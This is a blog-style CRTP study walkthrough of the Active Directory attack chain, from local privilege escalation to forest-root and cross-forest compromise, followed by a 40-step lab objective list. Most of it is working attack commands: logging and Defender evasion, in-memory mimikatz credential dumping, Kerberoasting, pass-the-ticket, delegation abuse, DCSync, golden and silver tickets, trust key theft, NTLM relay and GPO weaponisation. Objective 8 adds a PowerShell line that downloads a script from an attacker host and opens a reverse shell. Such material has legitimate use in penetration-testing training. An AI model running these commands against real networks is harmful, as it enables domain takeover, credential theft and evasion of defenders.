---
title: "The Active Directory Attack Chain, Command by Command"
date: 2026-11-18
category: "CRTP"
nav_title: "Lab flags"
nav_order: 2
tags: [CRTP, Active Directory, Kerberos, Red Team]
excerpt: "A full methodology walkthrough of the classic AD attack chain - local privilege escalation to forest root - with every command and the reasoning behind why you use it (and when you shouldn't). Generic targets, no lab solutions."
status: published
---

This is the companion to my [CRTP exam writeup](crtp-exam-experience.html): the *technical* side, broken down phase by phase with the commands and - more importantly - the **why** behind each one. Understanding *why* a command works is what lets you adapt when the exact syntax fails.

> **Scope:** every target here is generic (`corp.local`, `DC01`, `SRV01`, `<ATTACKER_IP>`, `<NTLM_HASH>`). These are standard, publicly documented Active Directory attacks - not a walkthrough of any specific lab or exam. Swap placeholders for your own authorized environment.

> **Tooling note (OPSEC):** Modern AD is monitored. Loading offensive scripts triggers **AMSI (Antimalware Scan Interface)** and **script-block logging**, and dumping credentials trips EDR. Throughout, I note where evasion matters and why - but on a real engagement, *loud* tooling burns your access.

---

## Phase 0 - Operating quietly

Before touching anything, reduce your footprint.

```powershell
# Launch tooling through InviShell to defeat PowerShell enhanced logging
# (patches ETW + ScriptBlock logging for the child process)
C:\Tools\InviShell\RunWithRegistryNonAdmin.bat
```

**Why:** PowerShell v5 logs every script block you run. Enhanced logging is the single biggest reason noisy operators get caught. InviShell gives you a child shell with that logging neutralised - *before* you load PowerView or mimikatz.

**Why not just disable logging globally?** That requires admin, it's itself a loud event, and it persists - defenders notice logging going dark. Scoping evasion to your process is quieter and reversible.

---

::meme STEALTH MODE: ENGAGED || NARRATOR: "IT WAS NOT, IN FACT, ENGAGED."

## Phase 1 - Local privilege escalation

You usually start as a normal domain user on a workstation. First goal: local admin on your own box, because that unlocks credential dumping.

```powershell
# Enumerate local privesc vectors
. C:\Tools\PowerUp.ps1
Invoke-AllChecks
```

`Invoke-AllChecks` looks for unquoted service paths, modifiable service binaries, weak service ACLs, autoruns, and `AlwaysInstallElevated`. A common hit is a **third-party service running as SYSTEM whose binary or service config you can modify**.

```powershell
# Abuse a service you can reconfigure to add yourself to local admins
Invoke-ServiceAbuse -Name '<VulnerableService>' -UserName 'corp\studentx'
net localgroup administrators     # verify, then log off/on to apply
```

**Why this:** modifying the service's binPath makes the SYSTEM-level service run *your* command on restart - clean, reliable, no exploit code.

**Why not a kernel exploit?** Memory-corruption exploits are unstable, often flagged, and unnecessary when a misconfiguration hands you the same result. In AD, *configuration beats exploitation* almost every time.

```powershell
# Once local admin, reduce interference for credential tooling
Set-MpPreference -DisableRealtimeMonitoring $true
```

**Why / why not:** disabling Defender real-time scanning lets katz-style tooling run, but it's a **detectable** change - on a monitored network, prefer in-memory, obfuscated loaders over flipping Defender off.

---

::meme "CAN YOU GET ADMIN?" || ME, HOLDING SeImpersonatePrivilege: "DON'T THREATEN ME WITH A GOOD TIME"

## Phase 2 - Domain enumeration

With a foothold, map the domain. You cannot attack what you cannot see.

```powershell
. C:\Tools\PowerView.ps1

# Users, groups, computers
Get-DomainUser    | select samaccountname, memberof
Get-DomainGroup  '*admin*'
Get-DomainComputer | select dnshostname, operatingsystem

# High-value misconfigurations
Get-DomainUser -SPN                      # Kerberoastable accounts
Get-DomainComputer -Unconstrained        # unconstrained delegation
Get-DomainComputer -TrustedToAuth        # constrained delegation
Get-DomainUser -TrustedToAuth
Get-DomainTrust ; Get-ForestTrust        # trust direction matters later
```

Then feed a graph tool:

```powershell
# Collect with SharpHound, analyse in BloodHound
. C:\Tools\SharpHound.ps1
Invoke-BloodHound -CollectionMethod All -ZipFileName loot.zip
```

**Why BloodHound:** delegation paths and nested ACL abuse (`GenericAll`, `WriteDacl`, `AddMember`) are nearly invisible in a terminal but obvious as a graph. The exam - and real engagements - reward *seeing the path*, and BloodHound is how you see it.

**Why not rely on BloodHound alone?** Its data is a snapshot and can miss session/edge cases; always confirm a path manually with PowerView before you spend hours on it.

---

::meme BLOODHOUND, FIRST RUN || *FINDS 400 PATHS TO DOMAIN ADMIN* "WELL, THAT'S HORRIFYING"

## Phase 3 - Hunting access and credentials

### Find where your current user is already admin
```powershell
. C:\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess -Domain corp.local
```
**Why:** before stealing new creds, check what your *current* identity can already reach via PowerShell Remoting - the cheapest pivot is the one you already have.

### Kerberoasting
```powershell
# Request TGS tickets for SPN-bearing accounts, crack offline
Rubeus.exe kerberoast /outfile:hashes.txt
hashcat -m 13100 hashes.txt rockyou.txt
```
**Why this works:** any domain user can request a service ticket (**TGS, Ticket Granting Service**) for an account with an **SPN (Service Principal Name)**. The ticket is encrypted with the service account's password hash, so you crack it **offline** - no lockouts, no noise on the target service.

**Why not online password spraying?** Spraying risks account lockouts and generates failed-logon events. Kerberoasting touches only the DC's normal ticket flow and cracks on *your* hardware.

### Dumping credentials from memory
```powershell
# Use a loader to run katz-family tooling in memory (evades on-disk AV)
C:\Tools\Loader.exe -path C:\Tools\SafetyKatz.exe -args "sekurlsa::logonpasswords" "exit"
```
**Why in-memory / loader:** writing mimikatz.exe to disk is an instant AV hit. A reflective loader runs it from memory. **Why not plain mimikatz?** On any defended host it's signatured - you'll lose the shell and alert the SOC.

---

::meme THE ADMIN WHO LEFT CREDS IN A SHARE COMMENT || "YOU SHOULDN'T HAVE. NO, REALLY, YOU SHOULDN'T HAVE."

## Phase 4 - Lateral movement

Now reuse what you stole. Three ways, and when to pick each:

```powershell
# Pass-the-Hash via Impacket (from Linux)
psexec.py corp/user@<TARGET_IP> -hashes :<NTLM_HASH>

# Pass-the-Ticket: inject a forged/stolen TGT, then use native tools
Rubeus.exe asktgt /user:svcaccount /aes256:<AES256_KEY> /ptt
winrs -r:SRV01 cmd      # or PsExec64.exe, or Enter-PSSession
```

**Why Pass-the-Ticket over Pass-the-Hash?** PTT uses Kerberos (expected traffic) and works where NTLM is disabled; it's quieter. **Why keep PTH around?** When you only have an NTLM hash and no AES key, or the target still allows NTLM, PTH is the simpler path. Match the technique to what you looted.

**Prefer AES keys over RC4 hashes** when forging tickets - RC4 (`etype 23`) ticket requests increasingly stand out to detection rules; AES looks like normal modern Kerberos.

---

::meme "JUST ONE MORE PIVOT, I SWEAR" || - EVERY OPERATOR, THREE HOSTS DEEP AT 2 AM

## Phase 5 - Delegation abuse (the big one)

### Constrained delegation (S4U)
If you control an account with `msDS-AllowedToDelegateTo` set, you can impersonate **any** user to the services listed there.

```powershell
# Impersonate a Domain Admin to a target SPN using S4U
Rubeus.exe s4u /user:websvc /aes256:<AES256_KEY> \
  /impersonateuser:Administrator \
  /msdsspn:"CIFS/SRV01.corp.local" /ptt
```
**Why it works:** S4U2Self + S4U2Proxy let the account request a ticket "on behalf of" anyone - Kerberos trusts the delegation config. **The altservice trick:** a ticket for `CIFS` can often be rewritten to `HOST`, `LDAP`, etc., because the service name isn't cryptographically bound - turning file access into DCSync-capable `LDAP` access.

**Why constrained delegation is dangerous (defender view):** it's a standing backdoor to privileged identities. Mark sensitive accounts *"cannot be delegated,"* and audit `msDS-AllowedToDelegateTo` regularly.

### Unconstrained delegation + the printer bug
```powershell
# Monitor for incoming TGTs, then coerce the DC to authenticate to you
Rubeus.exe monitor /targetuser:DC01$ /interval:5 /nowrap
MS-RPRN.exe \\DC01.corp.local \\SRV01.corp.local   # printer-bug coercion
```
**Why:** a host with **unconstrained** delegation caches the full TGT of anyone who authenticates to it. Coerce the **DC's machine account** to authenticate (printer bug / MS-RPRN), capture its TGT, and you have the domain. **Why not wait passively?** Coercion means you don't have to hope a DA logs in - you *make* a privileged account connect.

### Resource-Based Constrained Delegation (RBCD)
```powershell
# If you can write to a computer's msDS-AllowedToActOnBehalfOfOtherIdentity
Set-DomainRBCD -Identity SRV01 -DelegateFrom 'studentx$'
```
**Why RBCD:** you configure delegation *from the resource side*, so any `GenericWrite`/`WriteDacl` over a computer object becomes full impersonation to it. **Why defenders miss it:** it lives in a single attribute most audits skip.

---

::meme NOT SURE IF MISCONFIGURATION || OR ACTIVE DIRECTORY JUST BEING ACTIVE DIRECTORY

## Phase 6 - Domain dominance

### DCSync
```powershell
# Needs replication rights (DS-Replication-Get-Changes) - NOT full DA
SafetyKatz.exe "lsadump::dcsync /user:corp\krbtgt" "exit"
```
**Why this is the crown jewel:** DCSync asks a DC to replicate a user's secrets *as if you were another DC*. Pull `krbtgt` and you can forge tickets forever. **Why it matters that it's not DA-only:** any account granted replication rights (often by accident via ACLs) can do this - which is why DCSync hunting is step one for defenders.

### Golden / Silver / Diamond tickets
```powershell
# Golden: forge a TGT with the krbtgt hash - impersonate anyone, domain-wide
Rubeus.exe golden /user:Administrator /id:500 /domain:corp.local \
  /sid:<DOMAIN_SID> /aes256:<KRBTGT_AES> /ptt

# Silver: forge a TGS for ONE service using that service account's hash
Rubeus.exe silver /service:HTTP/SRV01.corp.local /rc4:<SVC_HASH> \
  /sid:<DOMAIN_SID> /user:Administrator /ptt
```
**Golden vs Silver - why choose:** golden is total but relies on `krbtgt` (rotate it twice and every golden ticket dies). Silver is scoped to one service but **never talks to the DC** - stealthier, and survives `krbtgt` rotation. **Diamond** tickets modify a *real* TGT instead of forging from scratch, so they pass ticket-anomaly detections that catch golden tickets.

### Persistence footnotes
- **DSRM:** changing `DsrmAdminLogonBehavior` lets the DC's local DSRM admin log on over the network - a quiet DC backdoor.
- **SID history:** inject a high-privilege SID (e.g. Enterprise Admins, RID 519) into a ticket to escalate without group membership.

---

::meme DCSYNC DONE. KRBTGT ACQUIRED. || "I AM INEVITABLE." *SNAPS FINGERS*

## Phase 7 - Crossing the trust (child → forest root)

```powershell
# Inter-realm golden ticket: child krbtgt + parent Enterprise Admins SID
Rubeus.exe golden /user:Administrator /id:500 /domain:child.corp.local \
  /sid:<CHILD_SID> /sids:<PARENT_EA_SID-519> /aes256:<CHILD_KRBTGT_AES> /ptt
winrs -r:ROOT-DC.corp.local cmd
```
**Why it works:** within a forest, SIDs from the parent aren't filtered. Adding the parent's **Enterprise Admins** SID (`...-519`) via the `/sids` field escalates a child-domain golden ticket to the whole forest. **Why `/sids` and not `/groups`:** SID history is injected at the ticket level and honoured across the intra-forest trust - group membership wouldn't carry across domains.

**Defender takeaway:** enable **SID filtering** on trusts you don't fully control, and treat child-domain compromise as forest compromise until proven otherwise.

---

::meme "THE TRUST IS ONE-WAY, YOU'RE SAFE" || THE TRUST KEY: "ALLOW ME TO INTRODUCE MYSELF"

## CRTP flag walkthrough - every objective, in order

This is the sequence I actually worked, objective by objective, with the commands and tools I used. Targets are generalised - `corp.local` (forest root), `child.corp.local` (child domain), `DC01`/`ROOT-DC` (domain controllers), `CI01`/`MGMT01`/`ADMINSRV01`/`APPSRV01`/`SQL01` (member servers), `studentx` (your user), `<ATTACKER_IP>`, `<AES256_KEY>`, `<NTLM_HASH>`, `<DOMAIN_SID>`, `<ROOT_EA_SID>`. Swap in your own authorised values; I'm not publishing the lab's real names, keys or answer strings.

**Standing setup I reused throughout:**

```powershell
# 1) Defeat PowerShell logging for this shell
C:\Tools\InviShell\RunWithRegistryNonAdmin.bat
# 2) Load enumeration
. C:\Tools\PowerView.ps1
# 3) Serve tools over HTTP (HFS) from your box, and a catcher for shells
C:\Tools\netcat\nc64.exe -lvp 443
```

### Recon, ACLs & trusts

**1. SID of a member of a privileged group (e.g. Enterprise Admins).**

```powershell
Get-DomainGroupMember 'Enterprise Admins' -Domain corp.local | select MemberObjectClass, MemberSID
```
*Record the SID - reused for SID-history and inter-realm tickets later.*

**2. Display name of the GPO applied to the student OU.**

```powershell
Get-DomainGPO | select displayname
Get-DomainOU -Identity '<OU>' | select gplink   # match the GUID back to the GPO
```

**3. AD rights a group has over a specific user.**

```powershell
Get-DomainObjectAcl -SamAccountName '<targetuser>' -ResolveGUIDs | select ObjectDN, ActiveDirectoryRights
```
*Look for `GenericAll` / `WriteDacl` - that dictates the abuse.*

**4. Direction of the trust between two domains.**

```powershell
Get-DomainTrust
```

### Foothold & local privilege escalation

**5. Which service on your VM is abusable for local privesc.**

```powershell
Get-WmiObject -Class win32_service | select name, pathname, startname
. C:\Tools\PowerUp.ps1
Invoke-AllChecks
Invoke-ServiceAbuse -Name '<VulnService>' -UserName 'corp\studentx' -Verbose
net localgroup administrators     # verify, then log off/on
```

**6. Script that hunts local-admin access over PS Remoting.**

```powershell
. C:\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess -Domain corp.local
```

**7. The web-app/CI user (default credentials).**
*Reach the CI console and try default creds - confirm access, don't brute force.*

**8. Domain user the CI service runs as.**

```powershell
# On your box:
C:\Tools\netcat\nc64.exe -lvp 443
# In the CI job (Build Step -> Execute shell/batch), point at your HFS:
powershell iex (iwr http://<ATTACKER_IP>/Invoke-PowerShellTcp.ps1); Invoke-PowerShellTcp -Reverse -IPAddress <ATTACKER_IP> -Port 443
# Back in the caught shell:
$env:username
```

### GPO abuse

**9. The GPO attribute modified in a GPO-abuse chain.**

```bash
# Relay the CI machine's auth to LDAP and grab an interactive shell
sudo ntlmrelayx.py -t ldap://<DC-IP> -wh <ATTACKER_IP> --http-port '80,8080' -i --no-smb-server
```
```powershell
# Trigger auth from the CI host (shortcut using default creds), then from the relay shell:
write_gpo_dacl studentx {GPO-GUID}
```
```bash
# Weaponise the GPO to add yourself to local admins
cd /opt/GPOddity
sudo python3 gpoddity.py --gpo-id '{GPO-GUID}' --domain 'corp.local' \
  --username 'studentx' --password '<pw>' \
  --command 'net localgroup administrators studentx /add' \
  --rogue-smbserver-ip <ATTACKER_IP> --rogue-smbserver-share '<share>' --dc-ip '<DC-IP>' --smb-mode none
```
```powershell
Get-DomainGPO -Identity '<GPO>'   # confirm the file-path attribute changed
```
*The attribute that points the GPO at its payload share is the answer - read it before/after.*

### Credentials & Kerberos

**10. The process/service using a given service account.**

```powershell
Get-WmiObject win32_service | ? { $_.startname -match '<svc-account>' } | select name, startname
```

**11. NTLM hash of a service account (session-hunt → dump).**

```powershell
. C:\Tools\Invoke-SessionHunter.ps1
Get-DomainComputer | select -ExpandProperty dnshostname >> servers.txt
Invoke-SessionHunter -NoPortScan -RawResults -Targets servers.txt | select Hostname, UserSession, Access
# Reach the host where it's logged in, then run katz via a memory loader:
C:\Tools\Loader.exe -path C:\Tools\Rubeus.exe -args asktgt /user:<svc> /aes256:<AES256_KEY> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
```

**12. Where scheduled-task cleartext creds are extracted from.**

```powershell
# Credential vault, not LSASS:
Invoke-Mimi -Command '"token::elevate" "vault::cred /patch"'
```

**13-15. NTLM hashes of accounts present on an admin server.**

```powershell
Copy-Item C:\Tools\Invoke-Mimi.ps1 \\ADMINSRV01.corp.local\c$\'Program Files'
Enter-PSSession ADMINSRV01
cd 'C:\Program Files\'
.\Invoke-Mimi.ps1   # append: Invoke-Mimi -Command '"sekurlsa::ekeys"'
```
*Each account's hash comes from the host where it has a live session.*

**16. NTLM hash of `krbtgt`.**

```powershell
C:\Tools\Loader.exe -path C:\Tools\SafetyKatz.exe -args "lsadump::dcsync /user:corp\krbtgt" "exit"
```
*DCSync needs replication rights - no DC shell required.*

**17. NTLM hash of the domain Administrator.**

```powershell
# From a DC shell (via a forged ticket + winrs), patch LSA:
C:\Users\Public\Loader.exe -path http://127.0.0.1:8080/SafetyKatz.exe -args "lsadump::lsa /patch" "exit"
```

**18. Service whose Silver Ticket enables winrs / PS Remoting.**

```powershell
C:\Tools\Rubeus.exe silver /service:HTTP/DC01.corp.local /rc4:<NTLM_HASH> /sid:<DOMAIN_SID> /user:Administrator /ptt
winrs -r:DC01 cmd     # test which service actually lets you in
```

**19. Account whose secret backs a Diamond Ticket.**
*Conceptual: the account every TGT is signed with - `krbtgt`.*

**20. Registry key that changes DSRM admin logon behaviour.**
*Conceptual: a single DC `...\Control\Lsa` value controlling DSRM network logon.*

**21. Attack possible with replication rights and no DA.**
*Conceptual: DCSync (`DS-Replication-Get-Changes`).*

**22. SDDL string granting a user BA-equivalent rights on a WMI namespace.**

```powershell
. C:\Tools\RACE.ps1
Set-RemoteWMI -SamAccountName studentx -ComputerName DC01 -namespace 'root\cimv2' -Verbose
# Read the permissions field of the resulting ACE: (A;CI;<perms>;;;SID)
```

**23. SPN for which a TGS is requested (Kerberoast).**

```powershell
Get-DomainUser -SPN
C:\Tools\Rubeus.exe klist
```

### Lateral movement & delegation

**24. Domain user who is local admin on a specific server.**

```powershell
C:\Tools\Rubeus.exe asktgt /user:<appadmin> /aes256:<AES256_KEY> /opsec /createnetonly:C:\Windows\System32\cmd.exe /show /ptt
. C:\Tools\Find-PSRemotingLocalAdminAccess.ps1
Find-PSRemotingLocalAdminAccess -Domain corp.local
winrs -r:APPSRV01 cmd
```

**25. User compromised via the printer bug.**

```powershell
# Catch the DC machine account's TGT:
C:\Tools\Loader.exe -path http://127.0.0.1:8080/Rubeus.exe -args monitor /targetuser:DC01$ /interval:5 /nowrap
# Coerce it from an unconstrained host:
C:\Tools\MS-RPRN.exe \\DC01.corp.local \\APPSRV01.corp.local
C:\Tools\Rubeus.exe ptt /ticket:<captured-ticket>
klist
```

**26. Value of `msDS-AllowedToDelegateTo` on a host.**

```powershell
Get-DomainComputer -TrustedToAuth | select name, msds-allowedtodelegateto
```

**27. Alternate service reached via constrained delegation (altservice).**

```powershell
C:\Tools\Rubeus.exe s4u /user:<svc> /aes256:<AES256_KEY> /impersonateuser:Administrator \
  /msdsspn:"CIFS/DC01.corp.local" /altservice:ldap /ptt
klist   # note the alternate service in the ticket
```

**28. Computer where a user can configure RBCD.**

```powershell
Find-InterestingDomainAcl | ? { $_.identityreferencename -match '<user>' } | select ObjectDN, ActiveDirectoryRights
```

### Crossing domains & forests

**29. SID injected via SID-history to reach Enterprise Admins.**
*Use the forest-root EA SID (ends `-519`) in the `/sids` field of the inter-realm ticket below.*

**30. `krbtgt` hash of the forest root.**

```powershell
# Inter-realm golden ticket: child krbtgt + parent EA SID
C:\Tools\Rubeus.exe golden /user:Administrator /id:500 /domain:child.corp.local \
  /sid:<CHILD_SID> /sids:<ROOT_EA_SID> /aes256:<CHILD_KRBTGT_AES> /netbios:child /ptt
winrs -r:ROOT-DC.corp.local cmd
# Then DCSync the forest-root krbtgt:
C:\Tools\Loader.exe -path C:\Tools\SafetyKatz.exe -args "lsadump::dcsync /user:corp\krbtgt /domain:corp.local" "exit"
```

**31. Service / TGS requested from an external forest.**

```powershell
# Dump the inter-forest trust key, then forge an inter-realm TGT across the trust
C:\Tools\Loader.exe -path C:\Tools\SafetyKatz.exe -args "lsadump::dcsync /user:child\ext$" "exit"
```

**32. Confirm the forest trust and its direction to the external forest.**

```powershell
Get-DomainTrust
Get-ForestTrust
```
*Hint: a **bidirectional** forest trust is what makes everything below possible. Note the trusted forest's name and FQDN.*

**33. Find which of your principals can reach the external forest (foreign membership).**

```powershell
Get-DomainForeignGroupMember -Domain ext.local
Get-DomainForeignUser -Domain ext.local
```
*Hint: foreign ACLs/memberships are the "invited in" paths across the trust - this is your shortlist of cross-forest footholds.*

**34. Extract the inter-forest trust key (the trust account).**

```powershell
# On the forest root, DCSync the trust (TDO) account for the external forest
C:\Tools\Loader.exe -path C:\Tools\SafetyKatz.exe -args "lsadump::dcsync /user:corp\ext$" "exit"
```
*Hint: the trust account (`<trusted-forest>$`) key is what signs inter-realm tickets. Grab the AES/RC4 keys, not just the NTLM.*

**35. Forge an inter-realm TGT and request a service ticket into the external forest.**

```powershell
# Build the inter-realm referral ticket with the trust key, then ask for a TGS in the far forest
C:\Tools\Rubeus.exe asktgs /service:CIFS/EXT-DC.ext.local /dc:EXT-DC.ext.local /ticket:<referral.kirbi> /ptt
klist
```
*Hint: **SID filtering** on a forest trust strips privileged SIDs - you get *your* access in the far forest, not EA. Plan around that, don't fight it.*

**36. Kerberoast across the forest trust.**

```powershell
Get-DomainUser -SPN -Domain ext.local
C:\Tools\Rubeus.exe kerberoast /domain:ext.local /outfile:ext_roast.txt
hashcat -m 13100 ext_roast.txt rockyou.txt
```
*Hint: you can request TGS tickets for SPNs in the trusted forest from your own side - the ticket is still crackable offline.*

**37. Discover SQL database links that cross into the external forest.**

```powershell
. C:\Tools\PowerUpSQL.ps1
Get-SQLInstanceDomain | Get-SQLServerInfo
Get-SQLServerLink -Instance SQL01     # list linked servers, note any in ext.local
```
*Hint: linked SQL servers are a trust bridge the AD controls don't cover - a classic, overlooked way across a forest boundary.*

**38. Crawl the SQL links to reach the external SQL instance.**

```powershell
Get-SQLServerLinkCrawl -Instance SQL01 -Query "SELECT SYSTEM_USER, @@servername"
```
*Hint: `Get-SQLServerLinkCrawl` hops link-to-link automatically - watch the `@@servername` change until you land on the external host and check the login context you inherit there.*

**39. Enable/abuse `xp_cmdshell` on the linked external SQL for OS command execution.**

```powershell
# Where you hold sysadmin on the far instance, turn on xp_cmdshell and run a command
Get-SQLServerLinkCrawl -Instance SQL01 -Query "EXEC sp_configure 'show advanced options',1; RECONFIGURE; EXEC sp_configure 'xp_cmdshell',1; RECONFIGURE;"
Get-SQLServerLinkCrawl -Instance SQL01 -Query "EXEC master..xp_cmdshell 'whoami'"
```
*Hint: confirm `IsSysadmin` in the crawl output first - command execution only works where the inherited login is sysadmin on that node.*

**40. Enumerate your privileges on the external SQL host's OS.**

```powershell
Get-SQLServerLinkCrawl -Instance SQL01 -Query "EXEC master..xp_cmdshell 'whoami /priv'"
Get-SQLServerLinkCrawl -Instance SQL01 -Query "EXEC master..xp_cmdshell 'whoami /all'"
```
*Hint: the service account running MSSQL often holds `SeImpersonatePrivilege` - read the privilege list, because that single right is a well-known stepping stone to SYSTEM on the box.*

> Every step above is the same loop - **enumerate → act → verify** - and every value you'd report comes out of *your own* enumeration, not a memorised answer. Work it this way and no objective can trap you.

::meme 40 OBJECTIVES SURVIVED || AND 40 FRESH REASONS TO QUESTION YOUR LIFE CHOICES

## The one habit that ties it together

Every phase above starts with *enumeration* and ends with *verification* (`klist`, `set username`, `net localgroup`). The attackers who get lost are the ones who fire a technique and don't confirm the result before moving on. Enumerate → act → verify → document. That loop is the whole game.

---

*Next: standalone deep-dives on constrained delegation and DCSync, then CRTO (Certified Red Team Operator) when I clear it.*
